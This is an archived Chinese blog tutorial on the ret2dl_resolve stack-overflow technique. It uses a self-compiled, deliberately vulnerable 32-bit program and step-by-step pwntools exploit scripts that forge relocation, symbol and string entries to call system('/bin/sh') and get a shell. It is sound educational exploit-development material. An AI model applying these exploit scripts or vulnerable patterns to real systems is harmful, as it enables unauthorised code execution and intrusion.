---
title: ret2dl_resolve
author: xia0ji233
blog_name: xia0ji233's blog
blog_url: https://xia0ji233.pro/
source_url: https://xia0ji233.pro/2021/07/19/ret2dl_resolve
published_at: '2021-07-19'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags: []
summary: 有这么一个漏洞，他能在程序不提供任何输出函数的情况下执行`system("/bin/sh")`，没错，他就是`ret2dl_resolve`，这个我也认为是栈溢出的最后一关了，因此我现在就算是栈溢出毕业了吧hhhh。
license: 版权归原作者所有
content_hash: sha256:dbbdc8cf3ff09c06e05b26674b3cc031a7e3d646d291797ab0908500ef8c91f5
---

> **原文标题**：ret2dl_resolve
> **作者 / 博客**：xia0ji233（[xia0ji233's blog](https://xia0ji233.pro/)）
> **原文链接**：<https://xia0ji233.pro/2021/07/19/ret2dl_resolve>
> **发布日期**：2021-07-19 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

有这么一个漏洞，他能在程序不提供任何输出函数的情况下执行`system("/bin/sh")`，没错，他就是`ret2dl_resolve`，这个我也认为是栈溢出的最后一关了，因此我现在就算是栈溢出毕业了吧hhhh。

`elf`文件我们自给自足，自己编译，为了一步一步演示，还是给了一个输出函数，但是我们不通过这个输出函数去泄露`libc`的地址。

```c
#include <unistd.h>
#include <stdio.h>

void vuln()
{
    char buf[100];
    setbuf(stdin, buf);
    read(0, buf, 256);
}
int main()
{
    char buf[100] = "Welcome to the last stackoverflow";
    setbuf(stdout, buf);
    puts(buf);
    vuln();
    return 0;
}

$gcc -g ret2dlresolve.c -o bof -no-pie -fno-stack-protector -z relro -m32
```

我们编译32位的只开NX保护程序测试。

## _dl_runtime_resolve函数

`_dl_runtime_resolve`的原型是`_dl_runtime_resolve(link_map,reloc_offset)`参数`link_map`的参数传入在`reloc_offset`之后（根据32位函数调用约定），在动态链接中，所有函数的延迟绑定都需要用这个函数去寻址。寻址的时候eip会在`plt[0]`然后`push got[1],jmp got[2]`，`got[1]`就是`link_map`，`got[2]`就是`dl_runtime_resolve`函数了。

再次解释一遍第一次调用函数的流程。调用肯定是从plt表的对应位置调用的，plt表都会指向got表一个地址，got表在没有被写入函数地址时会`push`一个`reloc_arg`,然后`jmp plt[0]`，`plt`[0]有一段指令就是压`got[1]`做参数，然后`jmp dl_runtime_resolve`。然后拆开这个函数会发现它内部调用了`_dl_fixup`函数，这个函数就是用来找地址和回写`got`表的。

## 控制reloc_offset参数

对于这个程序，我们先把栈迁移到`.bss`段上，然后在这个段上精心构造`payload`就可，首先我们直接调用`plt[0]`，自己传`reloc_offset`参数。

```python
from pwn import *
context.log_level='debug'
proc='./bof'
elf=ELF(proc)
p=process(proc)
elf=ELF(proc)

read=elf.plt['read']
bss=0x804c024#readelf -S bof查看所有的段的地址
ppp_ret=0x08049331#ROPgadget
leave_ret=0x08049145
pop_ebp=0x08049333
stack_size=0x400
stack_start=bss+stack_size
buf_size=0x6c+4

payload=flat(
 buf_size*b'a'
,p32(read)+p32(ppp_ret)#弹出三个参数
,p32(0)+p32(stack_start)
,p32(100)
,p32(pop_ebp)#栈迁移
,p32(stack_start)
,p32(leave_ret)
)
p.sendlineafter(b'Welcome to the last stackoverflow',payload)

#gdb.attach(p)
sleep(1)
cmd=b'/bin/sh\0'
reloc_arg=0x10
plt_0=0x8049030

payload=flat(
 b'a'*4#这个给leave指令后的pop ebp，实际从下面开始执行
,p32(plt_0)
,p32(reloc_arg)
,b'a'*4
,p32(stack_start+92)
)
payload=payload.ljust(92,b'a')
payload+=cmd
p.send(payload)

p.interactive()
```

![](./images/01.webp)

可以看到我在没有直接调用puts的情况下输出了`/bin/sh`字符串。

但是可以看到，这里的第二个参数是我自己传的，为什么是`0x10`呢，`0x10`是`puts`函数的重定位项在`.rel.plt`段的偏移。重定位项是这么一个结构体

```c
typedef struct{
    Elf32_Addr r_offset; // 其实就是got表的地址
    Elf32_Word r_info; // 符号表索引，高三个字节指示了puts函数在.dynsym段上的偏移/16。
    //因此得出的偏移必须被16整除。
}Elf32_Rel;
```

由于我们有puts函数，所以`.rel.plt`段上有现成的结构体，我们现在主要来伪造`.rel.plt`重定位项的结构体。

## 伪造重定位项

我们只需要改第二个`payload`即可。

我们在栈上伪造的重定位项的地址

```c
fake_rel-.rel.plt_addr=reloc_offset
```

payload：

```python
rel_plt=0x8048388
sleep(1)
fake_puts=flat(p32(puts_got),p32(0x307))
cmd=b'/bin/sh\0'
reloc_arg=stack_start+20-rel_plt
plt_0=0x8049030

payload=flat(
 b'a'*4#这个给leave指令后的pop ebp，实际从下面开始执行
,p32(plt_0)
,p32(reloc_arg)
,b'a'*4
,p32(stack_start+92)
,fake_puts
)
payload=payload.ljust(92,b'a')
payload+=cmd
p.send(payload)
```

运行结果：

![](./images/02.webp)

## 伪造符号

既然`r_info`我们可以控制，自然我们也能把它的偏移改到我们可以控制的地址当中，然后在那里伪造一个符号结构体。

我们来看看符号`ELF32_Sym`的结构体

```c
typedef struct
{
    Elf32_Word st_name; // Symbol name(string tbl index)
    Elf32_Addr st_value; // Symbol value
    Elf32_word st_size; // Symbol size
    unsigned char st_info; // Symbol type and binding
    unsigned char st_other; // symbol visibility under glibc>=2.2
    Elf32_Section st_shndx; // Section index
}Elf32_Sym;
```

然后构造出`payload`

```python
plt_0=0x8049030
rel_plt=0x8048388
dynsym=0x8048248
str_tab=0x80482D8
cmd=b'/bin/sh\0'

align=0x10-(stack_start+28-dynsym)%0x10
fake_sym_addr=stack_start+28+align
r_info=(((fake_sym_addr-dynsym)//16)<<8)|0x7
fake_puts=flat(p32(puts_got),p32(r_info))

reloc_arg=stack_start+20-rel_plt
fake_sym=flat(p32(0x1a),p32(0)*2,p32(0x12))

payload=flat(
 b'a'*4#这个给leave指令后的pop ebp，实际从下面开始执行
,p32(plt_0)
,p32(reloc_arg)
,b'a'*4
,p32(stack_start+92)
,fake_puts
,align*b'a'
,fake_sym
)
payload=payload.ljust(92,b'a')
payload+=cmd
p.send(payload)
```

## 伪造字符串

最后一步就是在某个地方写上`puts`然后修改`st_name`到那个`puts`就可，然后把`puts`替换成`system`

```python
python

from pwn import *
context.log_level='debug'
proc='./bof'
elf=ELF(proc)
p=process(proc)
elf=ELF(proc)

puts_got=elf.got['puts']
read=elf.plt['read']
bss=0x804c024#readelf -S bof查看所有的段的地址
ppp_ret=0x08049331#ROPgadget
leave_ret=0x08049145
pop_ebp=0x08049333
stack_size=0x800
stack_start=bss+stack_size
buf_size=0x6c+4

payload=flat(
 buf_size*b'a'
,p32(read)+p32(ppp_ret)#弹出三个参数
,p32(0)+p32(stack_start)
,p32(100)
,p32(pop_ebp)#栈迁移
,p32(stack_start)
,p32(leave_ret)
)
p.sendlineafter(b'Welcome to the last stackoverflow',payload)

sleep(1)
#gdb.attach(p)

plt_0=0x8049030
rel_plt=0x8048388
dynsym=0x8048248
str_tab=0x80482D8
cmd=b'/bin/sh\0'

align=0x10-(stack_start+28-dynsym)%0x10
fake_sym_addr=stack_start+28+align
r_info=(((fake_sym_addr-dynsym)//16)<<8)|0x7
fake_puts=flat(p32(puts_got),p32(r_info))

str_addr=fake_sym_addr+0x10
st_name=str_addr-str_tab

reloc_arg=stack_start+20-rel_plt
fake_sym=flat(p32(st_name),p32(0)*2,p32(0x12))

payload=flat(
 b'a'*4#这个给leave指令后的pop ebp，实际从下面开始执行
,p32(plt_0)
,p32(reloc_arg)

,p32(stack_start+92)*2
,fake_puts
,align*b'a'
,fake_sym
,b'system\0'
)
print(st_name)
payload=payload.ljust(92,b'a')
payload+=cmd
#gdb.attach(p)
p.send(payload)

p.interactive()
```

![](./images/03.webp)

完结撒花，开始学堆。
